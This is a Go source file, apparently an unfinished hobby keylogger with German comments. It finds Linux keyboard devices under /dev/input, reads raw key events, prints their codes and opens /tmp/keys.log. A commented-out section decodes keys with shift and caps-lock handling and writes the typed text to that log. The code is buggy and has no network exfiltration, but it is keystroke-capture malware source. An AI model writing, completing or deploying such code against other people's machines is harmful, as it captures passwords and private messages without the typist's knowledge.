package main

import (
	"encoding/binary"
	"fmt"
	"os"
	"path/filepath"
	"strings"
	"sync"
	//"golang.org/x/tools/go/analysis/passes/defers"
)

type inputEvent struct {
	inputType  int
	inputCode  int
	inputValue int
}

func newInputEvent() *inputEvent {
	return &inputEvent{}
}

var shiftPressed bool = false
var capsLockActive bool = false

func sliceContains(sliceOfStrings []string, toCheck string) bool {
	for _, item := range sliceOfStrings {
		if item == toCheck {
			return true
		}
	}
	return false
}

// findKeyboardEvent sucht automatisch das richtige Keyboard-Event (inshallah)
func findKeyboardEvent() ([]string, error) {
	basePath := "/dev/input/by-path"
	entries, err := os.ReadDir(basePath)
	result := make([]string, 0)
	if err != nil {
		return result, fmt.Errorf("could not read %s: %w", basePath, err)
	}

	for _, entry := range entries {
		name := entry.Name()
		if strings.Contains(name, "kbd") || strings.Contains(name, "keyboard") {
			fullPath := filepath.Join(basePath, name)
			target, err := os.Readlink(fullPath)
			if err != nil {
				continue
			}
			newPath := filepath.Join("/dev/input", filepath.Base(target))
			if !sliceContains(result, newPath) {
				result = append(result, newPath)
			}
		}
	}
	if len(result) == 0 {
		return result, fmt.Errorf("no keyboard event found in %s", basePath)
	}
	return result, nil
}

func logInputPath(path string, data chan (inputEvent)) {
	f, err := os.Open(path)
	if err != nil {
		fmt.Fprintln(os.Stderr, "Error opening keyboard device:", err)
		os.Exit(2)
	}
	defer f.Close()

	b1 := make([]byte, 24)
	for {
		_, err := f.Read(b1)
		if err != nil {
			fmt.Println("Error reading input event:", err)
			return
		}

		ie := newInputEvent()
		ie.inputType = int(binary.LittleEndian.Uint16(b1[16:18]))
		ie.inputCode = int(binary.LittleEndian.Uint16(b1[18:20]))
		ie.inputValue = int(binary.LittleEndian.Uint32(b1[20:24]))

		if ie.inputType == 1 {
			data <- *ie
		}
	}
}

func main() {
	//codes := mapCodes("/usr/include/linux/input-event-codes.h")
	// bei mir event2
	paths, err := findKeyboardEvent()
	if err != nil {
		fmt.Fprintln(os.Stderr, "Error while trying to find the keyboard event:", err)
		os.Exit(1)
	}

	// tmp erstmal wegen root rechten
	logFilePath := "/tmp/keys.log"
	logFile, err := os.OpenFile(logFilePath, os.O_CREATE|os.O_WRONLY|os.O_APPEND, 0644)
	if err != nil {
		fmt.Fprintln(os.Stderr, "Cannot open log file:", err)
		os.Exit(1)
	}
	defer logFile.Close()

	fmt.Println("Using keyboard event:", paths)
	fmt.Println("Logging keys to:", logFilePath)

	var wg sync.WaitGroup
	wg.Add(2)

	data := make(chan inputEvent)

	for _, path := range paths {
		wg.Add(1)
		go func(path string, data chan (inputEvent)) {
			logInputPath(path, data)
			defer wg.Done()
		}(path, data)
	}

	go func() {

	}()

	go func() {
		defer wg.Done()
		for {
			keylog := <-data

			fmt.Printf("Type: %d, Code: %d, Value: %d/n",
				keylog.inputType,
				keylog.inputCode,
				keylog.inputValue)
		}

	}()

	wg.Wait()
}

// defer wg.Done()
// for {
// 	keylog := <-data
// 	key := codes[keylog.inputCode]

// 	if key == "LEFTSHIFT" || key == "RIGHTSHIFT" {
// 		if keylog.inputValue == 1 {
// 			shiftPressed = true
// 		} else if keylog.inputValue == 0 {
// 			shiftPressed = false
// 		}
// 		continue
// 	}
// 	if key == "CAPSLOCK" && keylog.inputValue == 1 {
// 		capsLockActive = !capsLockActive
// 		continue
// 	}

// 	if keylog.inputValue > 0 {
// 		isUpper := shiftPressed == !capsLockActive

// 		if key == "ENTER" {
// 			_, _ = logFile.WriteString("\n")
// 			fmt.Println()
// 		} else if key == "SPACE" {
// 			_, _ = logFile.WriteString(" ")
// 			fmt.Print(" ")
// 		} else {
// 			char := key

// 			if isUpper {
// 				char = strings.ToUpper(char)
// 			} else {
// 				char = strings.ToLower(char)
// 			}
// 			_, _ = logFile.WriteString(char)
// 			fmt.Print(char)
// 		}
// 		_ = logFile.Sync()
// 	}
// }
